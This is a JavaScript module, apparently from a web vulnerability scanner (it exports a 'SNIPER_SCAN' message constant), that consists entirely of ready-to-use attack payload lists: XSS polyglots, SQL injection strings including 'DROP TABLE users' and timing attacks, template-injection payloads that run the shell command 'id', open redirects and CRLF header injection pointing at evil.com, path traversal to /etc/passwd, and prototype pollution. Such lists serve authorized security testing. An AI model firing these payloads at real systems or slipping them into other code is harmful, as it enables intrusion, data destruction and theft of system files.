// XSS Polyglots
export const XSS_POLYGLOTS = [
    `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>`,
    `"><img src=x onerror=alert(1)>`,
    `'"><iframe src=javascript:alert(1)>`,
    `"><script>alert(1)</script>`,
    `<img/src=x onerror=alert(1)//>`,
    `<svg onload=alert(1)>`,
    `<details open ontoggle=alert(1)>`,
    `"><svg><script>alert&#40;1&#41;</script>`,
    `'-alert(1)-'`,
    `\`;alert(1)//`
];

// SQL Injection
export const SQLI_PAYLOADS = [
    `' OR '1'='1`,
    `' UNION SELECT 1, version() --`,
    `admin' --`,
    `' OR 1=1--`,
    `" OR ""="`,
    `1' ORDER BY 1--+`,
    `' AND 1=1 UNION ALL SELECT 1,NULL,'<script>alert(1)</script>',table_name FROM information_schema.tables WHERE 2>1--`,
    `1; DROP TABLE users--`,
    `' WAITFOR DELAY '0:0:5'--`,
    `1' AND SLEEP(5)#`
];

// SSTI (Template Injection)
export const SSTI_PAYLOADS = [
    `{{7*7}}`,
    `\${7*7}`,
    `<%= 7*7 %>`,
    `#{7*7}`,
    `{7*7}`,
    `{{constructor.constructor('return this')()}}`,
    `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`,
    '${{<%[%\'"}}%\\\\',
    `{{''.__class__.__mro__[2].__subclasses__()}}`,
];

// Open Redirect
export const OPEN_REDIRECT_PAYLOADS = [
    `//evil.com`,
    `/\\evil.com`,
    `https://evil.com`,
    `//evil.com/%2f..`,
    `///evil.com`,
    `//%09/evil.com`,
    `java%0d%0ascript%0d%0a:alert(0)`,
    `//google%E3%80%82com`
];

// CRLF Injection
export const CRLF_PAYLOADS = [
    `%0d%0aSet-Cookie:crlfinjection=true`,
    `%0d%0aLocation:https://evil.com`,
    `%0ASet-Cookie:crlf=injection`,
    `%E5%98%8A%E5%98%8DSet-Cookie:crlf=injection`,
    `\\r\\nX-Injected: true`
];

// Path Traversal
export const PATH_TRAVERSAL_PAYLOADS = [
    `../../../etc/passwd`,
    `..\\..\\..\\windows\\system32\\drivers\\etc\\hosts`,
    `....//....//....//etc/passwd`,
    `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
    `..%252f..%252f..%252fetc/passwd`,
    `/etc/passwd%00.png`,
    `....\\\\....\\\\etc/passwd`
];

// Prototype Pollution
export const PROTO_POLLUTION_PAYLOADS = [
    `__proto__[polluted]=true`,
    `constructor.prototype.polluted=true`,
    `__proto__.polluted=true`,
    `?__proto__[test]=polluted`,
    `?constructor[prototype][test]=polluted`
];

// Combined legacy export for backward compat
export const POLYGLOTS = [
    ...XSS_POLYGLOTS,
    ...SQLI_PAYLOADS.slice(0, 3),
    ...SSTI_PAYLOADS.slice(0, 3)
];

export const MSG_SNIPER_SCAN = 'SNIPER_SCAN';
